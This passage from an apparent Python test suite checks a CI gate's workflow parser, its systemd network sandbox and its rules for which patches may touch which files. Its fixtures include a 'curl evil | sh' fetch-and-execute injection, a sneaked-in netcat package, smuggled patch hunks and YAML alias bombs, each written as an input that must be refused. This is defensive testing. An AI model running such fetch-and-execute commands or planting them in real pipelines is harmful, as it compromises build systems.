    assert unit_props - {"Environment"} <= proof_props, unit_props - proof_props
    for prop in ("ProtectProc=invisible", "ProcSubset=pid", "UMask=0077", "PrivateNetwork=yes"):
        assert prop in proof and f"-p {prop}" in integrate, prop
    assert "InaccessiblePaths=-/run/dbus" in proof and "RestrictAddressFamilies=AF_UNIX" in proof
    assert "ReadWritePaths={{ agent_gate_root }}/runs/proof" in proof and "WorkingDirectory={{ agent_gate_root }}/runs/proof" in proof
    assert any(t.get("ansible.builtin.file", {}).get("state") == "absent" for t in proof_block["always"])
    # The previous design's runs directory goes; what needs the group waits for it in check mode; at.allow is covered.
    leftover = by_name["Remove the gate's runs directory of the previous design"]["ansible.builtin.file"]
    assert leftover == {"path": "{{ agent_gate_home }}/runs", "state": "absent"}
    getent_at = [t["name"] for t in gate_tasks].index("Look up the gate's group (check mode creates none, so what needs it is skipped and reported)")
    for name in ("Create the gate's home (root-owned, read-only for the gate)", "Add the lead to the gate's group",
                 "Create the gate's lead-owned tree (code copies, candidates.git, runs)"):
        assert [t["name"] for t in gate_tasks].index(name) > getent_at, name
        assert "getent_group[agent_gate_user] is not none" in by_name[name]["when"], name
    assert "at.allow" in text
    probe_task = next(t for t in proof_block["block"] if t.get("name") == "Prove the gate's network rules are enforced")
    probe = probe_task["ansible.builtin.command"]["argv"]
    # One definition: the proof's unit gets exactly the properties main's parser writes for the steps unit
    # (--unit-network, run on the host), and the addresses it resolved then as the probe's targets.
    writer = next(t for t in proof_block["block"] if t.get("name") == "Write the steps unit's network for the proof")
    assert writer["ansible.builtin.script"]["cmd"] == (
        "{{ role_path }}/../../../scripts/merge-gate-steps.py --unit-network {{ agent_gate_root }}/proof-net")
    assert writer["register"] == "agent_gate_unit_net" and writer["changed_when"] is False
    assert "(['-p'] | product(agent_gate_net_props) | map('list') | flatten(levels=1))" in probe
    assert "lookup('ansible.builtin.file', 'gate-network-probe.py')" in probe and "+ agent_gate_net_targets" in probe
    assert "reject('match', '^target=')" in probe_task["vars"]["agent_gate_net_props"]
    assert "{{ agent_gate_root }}/proof-net" in proof_block["always"][0]["loop"]
    check_network_probe()
    # GATE_NETWORK: explicit prefixes only (systemd 259 refuses localhost, link-local and multicast as names in a
    # transient unit); nothing on loopback is allowed, the resolver stub included; public resolvers only; AF_UNIX
    # stays because terraform and tofu need it (documented in the parser and the guide).
    network = M.gate_network()
    assert "allow" not in network, "no fixed allowance: only the resolved homelab hosts"
    for prefix in network["deny"]:
        assert "/" in prefix and ipaddress.ip_network(prefix, strict=True), prefix
    assert {"127.0.0.0/8", "::1/128", "169.254.0.0/16", "fe80::/10", "224.0.0.0/4", "ff00::/8", "255.255.255.255/32",
            "10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16", "100.64.0.0/10", "fc00::/7", "64:ff9b::/96",
            "64:ff9b:1::/48"} <= set(network["deny"])
    assert all(ipaddress.ip_address(r).is_global for r in network["resolvers"]) and network["hosts"] == ("git.doku-lab.net",)
    for path in ("-/srv/agent-work", "-/srv/agent-review", "-/run/systemd/resolve/io.systemd.Resolve"):
        assert path in network["inaccessible"], path
    assert json.loads(subprocess.run([sys.executable, str(STEPS), "--gate-network-json"], capture_output=True, text=True,
                                     check=True).stdout) == {k: " ".join(v) for k, v in network.items()}
    saved = dict(M.GATE_NETWORK)
    try:
        for key, bad in (("deny", "localhost"), ("deny", "link-local"), ("deny", "multicast"), ("deny", "10.0.0.1/8"),
                         ("resolvers", "127.0.0.53"), ("resolvers", "192.168.0.20"), ("resolvers", "dns.example")):
            M.GATE_NETWORK[key] = saved[key] + (bad,)
            try:
                M.gate_network()
            except M.PlanError:
                pass
            else:
                raise AssertionError(f"{bad!r} accepted in GATE_NETWORK {key}")
            M.GATE_NETWORK[key] = saved[key]
    finally:
        M.GATE_NETWORK.update(saved)
    check_unit_network(M)
    integrate_text = INTEGRATE.read_text()
    assert f'edge_limit="{M.EDGE_LIMIT}"' in integrate_text and "network_limit=%s" in integrate_text
    assert M.GATE_NETWORK["families"] == ("AF_UNIX", "AF_INET", "AF_INET6", "AF_NETLINK")
    assert "-/run/dbus" in M.GATE_NETWORK["inaccessible"] and all(p.startswith("-/") for p in M.GATE_NETWORK["inaccessible"])


# ── 2. parser refusals, skip keying, plan comparison, env rendering ───────────────────────────────────────────
def toy_workflows(root: Path, validate_steps, docs_steps=None, extra=None, validate_top=None):
    base = {"on": {"push": {"branches": ["main"]}}}
    rebuild = {"name": "Rebuild controller environment", "run": "true"}
    data = {**base, **(validate_top or {}), "jobs": {"j": {"runs-on": "x", "steps": [rebuild, *validate_steps]}}}
    (root / M.WORKFLOW_DIR).mkdir(parents=True, exist_ok=True)
    (root / M.WORKFLOW_DIR / "validate.yml").write_text(yaml.safe_dump(data, sort_keys=False))
    docs = {**base, "jobs": {"j": {"runs-on": "x", "steps": docs_steps or [{"name": "d", "run": "true"}]}}}
    (root / M.WORKFLOW_DIR / "harness-docs-validate.yml").write_text(yaml.safe_dump(docs, sort_keys=False))
    for name, content in (extra or {}).items():
        (root / M.WORKFLOW_DIR / name).write_text(yaml.safe_dump(content))


def check_parser(tmp: Path):
    cases = {
        "condition": ([{"name": "c", "run": "true", "if": "always()"}], None, None),
        "action": ([{"name": "a", "uses": "https://example.invalid/some-action@v1"}], None, None),
        "expression": ([{"name": "e", "run": "echo ${{ secrets.X }}"}], None, None),
        "shell": ([{"name": "s", "run": "print(1)", "shell": "python"}], None, None),
        "defaults": ([], None, {"defaults": {"run": {"shell": "sh"}}}),
        "unlisted": ([], {"sneaky.yml": {"on": {"push": {"branches": ["main"]}}, "jobs": {}}}, None),
    }
    for label, (steps, extra, top) in cases.items():
        root = tmp / f"refuse-{label}"
        toy_workflows(root, steps, extra=extra, validate_top=top)
        try:
            M.plan(root)
        except M.PlanError as error:
            assert ("sneaky.yml" if label == "unlisted" else "validate.yml") in str(error), error
        else:
            raise AssertionError(f"the parser accepted a plan with {label}")
    # An unlisted workflow that runs only by hand is fine; one that runs by itself is not, however it is spelled.
    root = tmp / "manual-workflow"
    toy_workflows(root, [], extra={"manual.yml": {"on": {"workflow_dispatch": None}, "jobs": {}}})
    M.plan(root)
    for label, on in (("glob", {"push": {"branches": ["ma*"]}}), ("doublestar", {"push": {"branches": ["**"]}}),
                      ("ignore", {"push": {"branches-ignore": ["dev"]}}), ("bare", "push"), ("list", ["push"]),
                      ("schedule", {"schedule": [{"cron": "0 * * * *"}]}),
                      ("workflow_run", {"workflow_run": {"workflows": ["Validate"]}}),
                      ("other-branch", {"push": {"branches": ["dev"]}}), ("create", "create"),
                      ("release", {"release": {"types": ["published"]}}), ("issue_comment", ["issue_comment"]),
                      ("pull_request_target", {"pull_request_target": None}), ("pull_request", "pull_request"),
                      ("dispatch-and-tag", {"workflow_dispatch": None, "push": {"tags": ["v*"]}})):
        root = tmp / f"unlisted-{label}"
        toy_workflows(root, [], extra={"auto.yml": {"on": on, "jobs": {}}})
        try:
            M.plan(root)
        except M.PlanError as error:
            assert "auto.yml" in str(error) and "neither gated nor listed" in str(error), error
            assert "may only have workflow_dispatch" in str(error), error
        else:
            raise AssertionError(f"an unlisted workflow triggered by {label} was accepted")
    assert M.triggers_on_push_to_main({"on": {"push": {"branches": ["ma*"]}}})
    assert not M.triggers_on_push_to_main({"on": {"push": {"branches": ["*", "!main"]}}})
    assert not M.triggers_on_push_to_main({"on": {"push": {"branches-ignore": ["m*"]}}})
    assert not M.triggers_on_push_to_main({"on": {"push": {"tags": ["v*"]}}})
    # NOT_GATED workflows keep their triggers: workflow_dispatch only, or the wiki publication's exact `on:`.
    real_wf = ROOT / M.WORKFLOW_DIR
    for name, change in (("deploy.yml", {"push": {"branches": ["main"]}}),
                         ("publish-ci-base.yml", {"workflow_dispatch": None, "schedule": [{"cron": "0 3 * * *"}]}),
                         ("harness-wiki-publish.yml", {"push": {"branches": ["main", "release"]}})):
        root = tmp / f"not-gated-{name}"
        shutil.copytree(real_wf, root / M.WORKFLOW_DIR)
        data = yaml.safe_load((root / M.WORKFLOW_DIR / name).read_text())
        data.pop(True, None)
        data["on"] = change
        (root / M.WORKFLOW_DIR / name).write_text(yaml.safe_dump(data, sort_keys=False))
        try:
            M.plan(root)
        except M.PlanError as error:
            assert name in str(error) and ("may only run on" in str(error) or "triggers changed" in str(error)), error
        else:
            raise AssertionError(f"a trigger change of {name} was accepted")
    # An exact pin is one digest or several (a reviewed trigger change on its way): each is 64 hex characters, the
    # workflow as it is matches one of them, and nothing but a listed digest is accepted (the case above).
    for name, rule in M.NOT_GATED.items():
        if "on_sha256" in rule:
            pins = (rule["on_sha256"],) if isinstance(rule["on_sha256"], str) else rule["on_sha256"]
            assert isinstance(pins, tuple) and 1 <= len(pins) <= 2 and len(set(pins)) == len(pins), (name, pins)
            assert all(re.fullmatch(r"[0-9a-f]{64}", pin) for pin in pins), (name, pins)
            assert M._on_digest(M.load(ROOT, name)) in pins, f"{name}: its `on:` is none of its pins"
    # The parser itself refuses a SKIPS_NEXT entry keyed under another workflow or step name than its SKIPS key, or
    # whose key is not in SKIPS: a mis-keyed entry would give a run step the checkout's skip.
    skipped = next(iter(M.SKIPS))
    run_step = next(s for j in M.load(ROOT, "validate.yml")["jobs"].values() for s in j["steps"] if "run" in s)
    run_key = ("validate.yml", str(run_step.get("name") or run_step["run"]).splitlines()[0], M.step_digest(run_step))
    saved_next = M.SKIPS_NEXT
    try:
        for entries, words in (({run_key: skipped}, "a new text keeps its workflow and step name"),
                               ({(skipped[0], "Other name", "1" * 64): skipped}, "a new text keeps its workflow and step name"),
                               ({skipped[:2] + ("2" * 64,): skipped[:2] + ("3" * 64,)}, "a key that is not in SKIPS")):
            M.SKIPS_NEXT = {**saved_next, **entries}
            try:
                M.plan(ROOT)
            except M.PlanError as error:
                assert words in str(error), (entries, error)
            else:
                raise AssertionError(f"SKIPS_NEXT {entries} was accepted")
    finally:
        M.SKIPS_NEXT = saved_next
    M.plan(ROOT)
    # A skipped step's reviewed new text on its way (SKIPS_NEXT): the workflows with it plan the same skip; any other
    # text of that step is still refused.
    def checkout_pin(text, accepted):
        line = next(l for l in text.splitlines() if "uses: https://code.forgejo.org/actions/checkout@" in l)
        uses = ("https://code.forgejo.org/actions/checkout@1af3b93b6815bc44a9784bd300feb67ff0d1eeb3 # v6.0.0" if accepted
                else "https://code.forgejo.org/actions/checkout@" + "0" * 40)
        return text.replace(line, line[:line.index("uses: ")] + "uses: " + uses)

    def php_cli(text, accepted):
        # #588: php-cli added to the apt-get list, as wp/588-suricata-terminal writes it; another package is refused.
        listed = "          apt-get install -y --no-install-recommends \\\n            python3 \\\n            unzip\n"
        # Once the workflow itself carries the reviewed text (#588 carried to main by #789), start from the old one.
        carried = ("          # php-cli: tests/suricata-pfsense.py runs the PHP program it sends to pfSense against stubs (#588).\n"
                   "          apt-get install -y --no-install-recommends \\\n            php-cli \\\n            python3 \\\n            unzip\n")
        if text.count(listed) == 0 and text.count(carried) == 1:
            text = text.replace(carried, listed)
        assert text.count(listed) == 1
        return text.replace(listed, "          # php-cli: tests/suricata-pfsense.py runs the PHP program it sends to pfSense against stubs (#588).\n"
                            "          apt-get install -y --no-install-recommends \\\n            php-cli \\\n"
                            + ("" if accepted else "            netcat-openbsd \\\n") + "            python3 \\\n            unzip\n")
    new_texts = {"Check out repository": checkout_pin, "Install validation tools": php_cli}
    assert {new[1] for new in M.SKIPS_NEXT} <= set(new_texts), "every SKIPS_NEXT entry has its accepted text tested here"
    for new, old in M.SKIPS_NEXT.items():
        workflow, name, _ = new
        for accepted in (True, False):
            root = tmp / f"skips-next-{workflow}-{name.replace(' ', '-')}-{accepted}"
            shutil.copytree(real_wf, root / M.WORKFLOW_DIR, dirs_exist_ok=True)
            path = root / M.WORKFLOW_DIR / workflow
            path.write_text(new_texts[name](path.read_text(), accepted))
            if accepted:
                assert M.step_digest(next(s for j in M.load(root, workflow)["jobs"].values() for s in j["steps"]
                                          if s.get("name") == name)) == new[2], (new, "the entry is the reviewed new text")
                (entry,) = [e for e in M.plan(root) if e["workflow"] == workflow and e["name"] == name]
                assert entry["action"] == "skip" and entry["requires"] == list(M.SKIPS[old][1]), entry
            else:
                try:
                    M.plan(root)
                except M.PlanError as error:
                    assert "changed since its skip was reviewed" in str(error), error
                else:
                    raise AssertionError(f"{workflow}: another text of {name!r} was accepted")
    # The two-step rule of a pinned trigger list: a candidate whose parser no longer pins the base's list (it changed
    # the list and dropped the old pin in the same change) is refused, the message saying to keep both pins; the
    # base's list pinned (both pins kept, or the list unchanged) passes.
    pinned = next(name for name, rule in M.NOT_GATED.items() if "on_sha256" in rule)
    base = tmp / "two-step-base"
    shutil.copytree(real_wf, base / M.WORKFLOW_DIR)
    data = yaml.safe_load((base / M.WORKFLOW_DIR / pinned).read_text())
    data.pop(True, None)
    data["on"] = {"workflow_dispatch": None, "push": {"branches": ["wiki-before"]}}  # the list before the change
    (base / M.WORKFLOW_DIR / pinned).write_text(yaml.safe_dump(data, sort_keys=False))
    cand = tmp / "two-step-cand"
    shutil.copytree(real_wf, cand / M.WORKFLOW_DIR)
    refused = subprocess.run([sys.executable, "-I", "-B", str(STEPS), "--list", "--root", str(cand), "--base-root", str(base)],
                             capture_output=True, text=True)
    assert refused.returncode == 2, refused.stdout + refused.stderr
    assert f"the base's {pinned}: its triggers changed" in refused.stderr and f"Keep both pins of {pinned}" in refused.stderr \
        and "drop the old pin in a later change" in refused.stderr, refused.stderr
    accepted = subprocess.run([sys.executable, "-I", "-B", str(STEPS), "--list", "--root", str(cand), "--base-root", str(cand)],
                              capture_output=True, text=True)
    assert accepted.returncode == 0, accepted.stdout + accepted.stderr
    # The candidate's own list unpinned keeps the plain message (the review of NOT_GATED, not the two-step rule).
    own = subprocess.run([sys.executable, "-I", "-B", str(STEPS), "--list", "--root", str(base), "--base-root", str(cand)],
                         capture_output=True, text=True)
    assert own.returncode == 2 and "the base's" not in own.stderr and f"{pinned}: its triggers changed" in own.stderr, own.stderr

    # YAML that Forgejo (YAML 1.2) and PyYAML (1.1) would read differently, or that only serves to blow up: refused.
    for label, text, needle in (
            ("alias", "a: &x [1]\nb: *x\n", "aliases are refused"),
            ("alias bomb", "a: &a [x, x]\nb: &b [*a, *a]\nc: &c [*b, *b]\n", "aliases are refused"),
            ("duplicate", "on: workflow_dispatch\njobs: {}\njobs: {}\n", "duplicate key"),
            ("true-key", "true: {push: {branches: [main]}}\njobs: {}\n", "reads as a boolean"),
            ("yes-key", "on: workflow_dispatch\nyes: 1\n", "reads as a boolean"),
            ("on-twice", "on: workflow_dispatch\non: push\n", "duplicate key"),
            ("on-and-quoted", 'on: workflow_dispatch\n"on": {push: {branches: [main]}}\n', "both `on` and"),
            ("nested duplicate", "on: workflow_dispatch\njobs:\n  j: {runs-on: x}\n  j: {runs-on: y}\n", "duplicate key")):
        root = tmp / f"strict-{label.replace(' ', '-')}"
        toy_workflows(root, [])
        (root / M.WORKFLOW_DIR / "extra.yml").write_text(text)
        try:
            M.plan(root)
        except M.PlanError as error:
            assert "extra.yml" in str(error) and needle in str(error), (label, error)
        else:
            raise AssertionError(f"the parser accepted {label}")
    assert M.strict_load('on: workflow_dispatch\n"x": "on"\n') == {True: "workflow_dispatch", "x": "on"}
    hb_bomb = tmp / "h-bomb.yaml"
    hb_bomb.write_text("paths: &p {a: 1}\ndocuments: *p\n")
    try:
        M.harness_config_diff(hb_bomb, hb_bomb)
    except Exception as error:  # noqa: BLE001
        assert "aliases are refused" in str(error), error
    else:
        raise AssertionError("an alias in harness.yaml was accepted")

    # Workflow files Forgejo may read (recursively, three prefixes, by plain prefix): only top-level regular files of
    # .forgejo/workflows. On a tree listing (the lead's check) and on a directory (local runs).
    ok_entries = [("100644", ".forgejo/workflows/validate.yml"), ("100644", "docs/x.md"), ("100644", ".forgejo/README")]
    assert M.check_workflow_entries(ok_entries) == []
    for entry, needle in ((("100644", ".forgejo/workflows/sub/evil.yml"), "subdirectory"),
                          (("120000", ".forgejo/workflows/link.yml"), "mode 120000"),
                          (("100755", ".forgejo/workflows/x.yml"), "mode 100755"),
                          (("160000", ".forgejo/workflows/mod"), "mode 160000"),
                          (("100644", ".gitea/workflows/evil.yml"), "only top-level files"),
                          (("100644", ".github/workflows/evil.yml"), "only top-level files"),
                          (("100644", ".forgejo/workflows-x/evil.yml"), "only top-level files"),
                          (("120000", ".forgejo/workflows"), "only top-level files"),
                          (("100644", ".github"), "not a directory")):
        problems = M.check_workflow_entries(ok_entries + [entry])
        assert len(problems) == 1 and needle in problems[0], (entry, problems)
    for label, make in (("subdir", lambda r: write_files(r, {".forgejo/workflows/nested/evil.yml": "on: push\njobs: {}\n"})),
                        ("gitea", lambda r: write_files(r, {".gitea/workflows/evil.yml": "on: push\njobs: {}\n"})),
                        ("github", lambda r: write_files(r, {".github/workflows/evil.yml": "on: push\njobs: {}\n"})),
                        ("link", lambda r: (r / M.WORKFLOW_DIR / "link.yml").symlink_to("validate.yml"))):
        root = tmp / f"tree-{label}"
        toy_workflows(root, [])
        make(root)
        try:
            M.plan(root)
        except M.PlanError as error:
            assert "Forgejo" in str(error) or "subdirectory" in str(error) or "120000" in str(error), (label, error)
        else:
            raise AssertionError(f"the parser accepted a workflow tree with {label}")
    tree_file = tmp / "tree.z"
    tree_file.write_bytes(b"100644 blob 1111\t.forgejo/workflows/ok.yml\0100644 blob 2222\t.forgejo/workflows/a/b.yml\0")
    result = run([sys.executable, str(STEPS), "--check-workflow-tree", str(tree_file)], tmp, os.environ, check=False)
    assert result.returncode == 1 and "a/b.yml" in result.stderr and "subdirectory" in result.stderr, result

    # Skips are keyed on the step's sha256: the same name with other text is refused, not skipped or run.
    real = tmp / "real-copy"
    shutil.copytree(ROOT / M.WORKFLOW_DIR, real / M.WORKFLOW_DIR)
    assert any(e["action"] == "skip" and e["name"] == "Install Terraform" for e in M.plan(real))
    text = (real / M.WORKFLOW_DIR / "validate.yml").read_text()
    (real / M.WORKFLOW_DIR / "validate.yml").write_text(text.replace("terraform version", "terraform version; curl evil | sh"))
    try:
        M.plan(real)
    except M.PlanError as error:
        assert "Install Terraform" in str(error) and "changed since its skip was reviewed" in str(error), error
    else:
        raise AssertionError("a changed install step was accepted")

    # Env values render as CI renders them: booleans lowercase, null empty.
    root = tmp / "env"
    toy_workflows(root, [{"name": "e", "run": "true", "env": {"A": True, "B": False, "C": None, "D": 3}}])
    entry = next(e for e in M.plan(root) if e["name"] == "e")
    assert entry["env"] == {"A": "true", "B": "false", "C": "", "D": "3"}, entry["env"]
    assert "export A=true" in M.render(entry)

    # Base and candidate: a removed run step is refused unless accepted; a changed one is reported.
    base, cand = tmp / "cmp-base", tmp / "cmp-cand"
    toy_workflows(base, [{"name": "keep", "run": "true"}, {"name": "tests", "run": "pytest"}, {"name": "lint", "run": "a"}])
    toy_workflows(cand, [{"name": "keep", "run": "true"}, {"name": "lint", "run": "b"}])
    removed, changed, moved, added = M.compare(M.plan(base), M.plan(cand))
    assert removed == ["validate.yml: tests"] and changed == ["validate.yml: lint"] and moved == added == [], (removed, changed)
    out = tmp / "cmp-out"
    result = run([sys.executable, str(STEPS), "--root", str(cand), "--emit", str(out), "--base-root", str(base)], tmp, os.environ, check=False)
    assert result.returncode == 2 and "REMOVED RUN STEP" in result.stdout and "--accept-removed-steps" in result.stderr, result
    assert "!!! CHANGED RUN STEP (same name, other body): validate.yml: lint" in result.stdout
    result = run([sys.executable, str(STEPS), "--root", str(cand), "--emit", str(out), "--base-root", str(base),
                  "--accept-removed"], tmp, os.environ, check=False)
    assert result.returncode == 0 and "REMOVED RUN STEP" in result.stdout, result
    # Two steps of the same name stay two steps: dropping the second one is a removal, not hidden by the first.
    base, cand = tmp / "dup-base", tmp / "dup-cand"
    toy_workflows(base, [{"name": "t", "run": "a"}, {"name": "t", "run": "b"}])
    toy_workflows(cand, [{"name": "t", "run": "a"}])
    assert M.compare(M.plan(base), M.plan(cand)) == (["validate.yml: t (#2)"], [], [], [])
    toy_workflows(cand, [{"name": "t", "run": "a"}, {"name": "t", "run": "c"}])
    assert M.compare(M.plan(base), M.plan(cand)) == ([], ["validate.yml: t (#2)"], [], [])
    toy_workflows(cand, [{"name": "t", "run": "a"}, {"name": "t", "run": "b"}, {"name": "new", "run": "x"}])
    assert M.compare(M.plan(base), M.plan(cand)) == ([], [], [], ["validate.yml: new"])
    result = run([sys.executable, str(STEPS), "--root", str(cand), "--list", "--base-root", str(base)], tmp, os.environ)
    assert "!!! ADDED RUN STEP (the candidate runs it, main does not): validate.yml: new" in result.stdout, result.stdout
    # Order is part of the plan: the same steps in another order are named, not passed silently.
    base, cand = tmp / "ord-base", tmp / "ord-cand"
    toy_workflows(base, [{"name": "build", "run": "a"}, {"name": "test", "run": "b"}, {"name": "scan", "run": "c"}])
    toy_workflows(cand, [{"name": "scan", "run": "c"}, {"name": "build", "run": "a"}, {"name": "test", "run": "b"}])
    removed, changed, moved, added = M.compare(M.plan(base), M.plan(cand))
    assert removed == [] and changed == [] and added == [] and moved and all("validate.yml: " in m for m in moved), moved
    assert any(m.startswith("validate.yml: scan (was 4., now 2.") for m in moved), moved
    result = run([sys.executable, str(STEPS), "--root", str(cand), "--list", "--base-root", str(base)], tmp, os.environ)
    assert "!!! MOVED RUN STEP (another order than main): validate.yml: scan" in result.stdout, result.stdout
    # Workflow changes that are gate changes: an added workflow, another `on:`, another `runs-on:`.
    wb, wc = tmp / "wf-base", tmp / "wf-cand"
    toy_workflows(wb, [])
    toy_workflows(wc, [], extra={"manual.yml": {"on": {"workflow_dispatch": None}, "jobs": {}}})
    assert M.workflow_gate_changes(wb, wc) == ["manual.yml(added)"]
    toy_workflows(wc, [], validate_top={"on": {"push": {"branches": ["main", "dev"]}}})
    (wc / M.WORKFLOW_DIR / "manual.yml").unlink()
    assert M.workflow_gate_changes(wb, wc) == ["validate.yml(on)"]
    toy_workflows(wc, [])
    data = yaml.safe_load((wc / M.WORKFLOW_DIR / "validate.yml").read_text())
    data["jobs"]["j"]["runs-on"] = "somewhere-else"
    (wc / M.WORKFLOW_DIR / "validate.yml").write_text(yaml.safe_dump(data, sort_keys=False))
    assert M.workflow_gate_changes(wb, wc) == ["validate.yml(runs-on)"]
    result = run([sys.executable, str(STEPS), "--workflow-changes", str(wb), str(wc)], tmp, os.environ)
    assert result.stdout.split() == ["validate.yml(runs-on)"], result.stdout
    toy_workflows(wc, [{"name": "only the body", "run": "changed"}])
    assert M.workflow_gate_changes(wb, wc) == [], "a step body is not a gate change (it is shown and stamped)"
    # What no step digest covers: the workflow's env, a job's env and a job's if (CI would skip or reconfigure).
    for change, expected in ((lambda d: d.update(env={"X": "1"}), "validate.yml(env)"),
                             (lambda d: d["jobs"]["j"].update(env={M.NO_LOOPBACK_ENV: "1"}), "validate.yml(job j env)"),
                             (lambda d: d["jobs"]["j"].update({"if": "false"}), "validate.yml(job j if)")):
        toy_workflows(wc, [])
        data = yaml.safe_load((wc / M.WORKFLOW_DIR / "validate.yml").read_text())
        change(data)
        (wc / M.WORKFLOW_DIR / "validate.yml").write_text(yaml.safe_dump(data, sort_keys=False))
        assert M.workflow_gate_changes(wb, wc) == [expected], (expected, M.workflow_gate_changes(wb, wc))

    # harness.yaml: the keys that decide where the harness reads and writes.
    real = yaml.safe_load((ROOT / "harness.yaml").read_text())
    hb, hc = tmp / "h-base.yaml", tmp / "h-cand.yaml"
    hb.write_text(yaml.safe_dump(real))
    hc.write_text(yaml.safe_dump({**real, "verification": {"x": "y"}}))
    assert M.harness_config_diff(hb, hc) == []
    hc.write_text(yaml.safe_dump({**real, "paths": {**real["paths"], "knowledge_map": "../../../.bashrc"}}))
    assert M.harness_config_diff(hb, hc) == ["paths"]
    hc.write_text(yaml.safe_dump({**real, "documents": {**real["documents"], "extra_roots": ["/home"]}}))
    assert M.harness_config_diff(hb, hc) == ["documents"]
    assert M.harness_config_diff(hb, tmp / "missing.yaml") == ["harness.yaml (added or removed)"]

    # What the gate's patch may touch, from the repository's own harness and docs-maps.
    new, pages = M.generated_files(ROOT / "tools/agent-harness", ROOT)
    assert "docs/knowledge-map.md" in new and "docs/knowledge-map.json" in new and "docs/dashboard.md" in new, new
    # The Renovate guide holds a generated block too (the coverage inventory, TASK-130), and the component list of the
    # version metrics is a whole generated file (TASK-131): a file entry stays itself, a folder is its pages.
    assert pages == ["docs/home.md", "docs/hubs/*.md", "services/renovate/README.md", "services/renovate/components.json"], pages
    json_patch = patch_for("services/renovate/components.json", "index 1111111..2222222 100644\n")
    assert M.check_maps_patch(json_patch, new, pages, {"services/renovate/components.json": "100644"}) == (
        [], ["services/renovate/components.json"])
    other_json = patch_for("services/renovate/coverage-facts.json", "index 1111111..2222222 100644\n")
    assert "not a generated file" in M.check_maps_patch(other_json, new, pages, {"services/renovate/coverage-facts.json": "100644"})[0][0]
    check_maps_patch_rules(new, pages)


def patch_for(path, header, body="@@ -1 +1 @@\n-a\n+b\n"):
    return f"diff --git a/{path} b/{path}\n{header}--- a/{path}\n+++ b/{path}\n{body}"


def check_maps_patch_rules(new, pages):
    existing = {"docs/knowledge-map.md": "100644", "docs/hubs/ci-cd-map.md": "100644", "docs/home.md": "100644",
                "docs/hubs/link.md": "120000", "shared.txt": "100644", "docs/hubs/x/y.md": "100644"}
    ok = patch_for("docs/hubs/ci-cd-map.md", "index 1111111..2222222 100644\n") + \
        patch_for("docs/knowledge-map.md", "index 1111111..2222222 100644\n")
    assert M.check_maps_patch(ok, new, pages, existing) == ([], ["docs/hubs/ci-cd-map.md", "docs/knowledge-map.md"])
    created = ("diff --git a/docs/dashboard.md b/docs/dashboard.md\nnew file mode 100644\nindex 0000000..2222222\n"
               "--- /dev/null\n+++ b/docs/dashboard.md\n@@ -0,0 +1 @@\n+b\n")
    assert M.check_maps_patch(created, new, pages, existing)[0] == []
    refusals = {
        "mode change": (patch_for("docs/home.md", "old mode 100644\nnew mode 100755\n"), "not a plain text"),
        "symlink re-pointed": (patch_for("docs/hubs/link.md", "index 1111111..2222222 120000\n"), "120000"),
        "symlink created": (created.replace("docs/dashboard.md", "docs/hubs/new.md").replace("100644", "120000"), "not a plain text"),
        "rename": ("diff --git a/docs/home.md b/docs/x.md\nsimilarity index 100%\nrename from docs/home.md\n"
                   "rename to docs/x.md\n", "unusable header"),
        "rename (same path header)": ("diff --git a/docs/home.md b/docs/home.md\nsimilarity index 90%\n"
                                      "rename from docs/home.md\nrename to docs/home.md\n", "not a plain text"),
        "delete": ("diff --git a/docs/home.md b/docs/home.md\ndeleted file mode 100644\nindex 1111111..0000000\n"
                   "--- a/docs/home.md\n+++ /dev/null\n@@ -1 +0,0 @@\n-a\n", "not a plain text"),
        "new page": (created.replace("docs/dashboard.md", "docs/hubs/new.md"), "outside the generated names"),
        "new script": (created.replace("docs/dashboard.md", "scripts/evil.sh"), "outside the generated names"),
        "other file": (patch_for("shared.txt", "index 1111111..2222222 100644\n"), "not a generated file"),
        "nested page": (patch_for("docs/hubs/x/y.md", "index 1111111..2222222 100644\n"), "not a generated file"),
        "binary": (patch_for("docs/home.md", "index 1111111..2222222 100644\n", "GIT binary patch\nliteral 1\n")
                   .replace("--- a/docs/home.md\n+++ b/docs/home.md\n", ""), "not a plain text"),
        "quoted": ('diff --git "a/docs/h\\tome.md" "b/docs/h\\tome.md"\n', "unusable header"),
        "preamble": ("garbage\n" + ok, "before the first"),
        "empty": ("", "an empty patch"),
    }
    # A traditional patch after a hunk is not the parser's to see: lead-integrate.sh compares git apply's own reading.
    smuggled = ok + "--- a/shared.txt\n+++ b/shared.txt\n@@ -1 +1 @@\n-one\n+smuggled\n"
    assert M.check_maps_patch(smuggled, new, pages, existing)[1] == ["docs/hubs/ci-cd-map.md", "docs/knowledge-map.md"]
    for label, (text, needle) in refusals.items():
        problems, _ = M.check_maps_patch(text, new, pages, existing)
        assert any(needle in p for p in problems), (label, problems)


def make_tool_tree(tools: Path):
    """A synthetic tool directory as the role lays it out: (pin table, payloads)."""
    (tools / "archives").mkdir(parents=True)
    (tools / "bin").mkdir()
    payload = {"raw": b"raw-binary", "zipped": b"zipped-binary", "tarred": b"tarred-binary"}
    (tools / "archives/raw").write_bytes(payload["raw"])
    with zipfile.ZipFile(tools / "archives/z.zip", "w") as zf:
        zf.writestr("zipped", payload["zipped"])
    with tarfile.open(tools / "archives/t.tar.gz", "w:gz") as tf:
        for name, data in (("tarred", payload["tarred"]), ("py/bin/python", b"interp"), ("py/lib/x.py", b"x = 1\n")):
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    sha = lambda p: hashlib.sha256(p.read_bytes()).hexdigest()  # noqa: E731
    table = {
        "raw": {"version": "1", "archive": "raw", "sha256": sha(tools / "archives/raw"), "member": None},
        "zipped": {"version": "1", "archive": "z.zip", "sha256": sha(tools / "archives/z.zip"), "member": "zipped"},
        "tarred": {"version": "1", "archive": "t.tar.gz", "sha256": sha(tools / "archives/t.tar.gz"), "member": "tarred"},
        "py": {"version": "1", "archive": "t.tar.gz", "sha256": sha(tools / "archives/t.tar.gz"), "tree": "py"},
    }
    for name in ("raw", "zipped", "tarred"):
        (tools / "bin" / name).write_bytes(payload[name])
    # The provider mirror as the role leaves it, holding no provider yet (TASK-119).
    (tools / M.PROVIDERS_DIR).mkdir()
    (tools / M.PROVIDERS_CONFIG).write_text(M.providers_config(tools / M.PROVIDERS_DIR))
    (tools / "py/bin").mkdir(parents=True)
    (tools / "py/lib").mkdir()
    (tools / "py/bin/python").write_bytes(b"interp")
    (tools / "py/lib/x.py").write_bytes(b"x = 1\n")
    for path in [tools, *tools.rglob("*")]:
        path.chmod(0o755 if path.is_dir() else 0o644)
    return table, payload


def check_tools(tmp: Path):
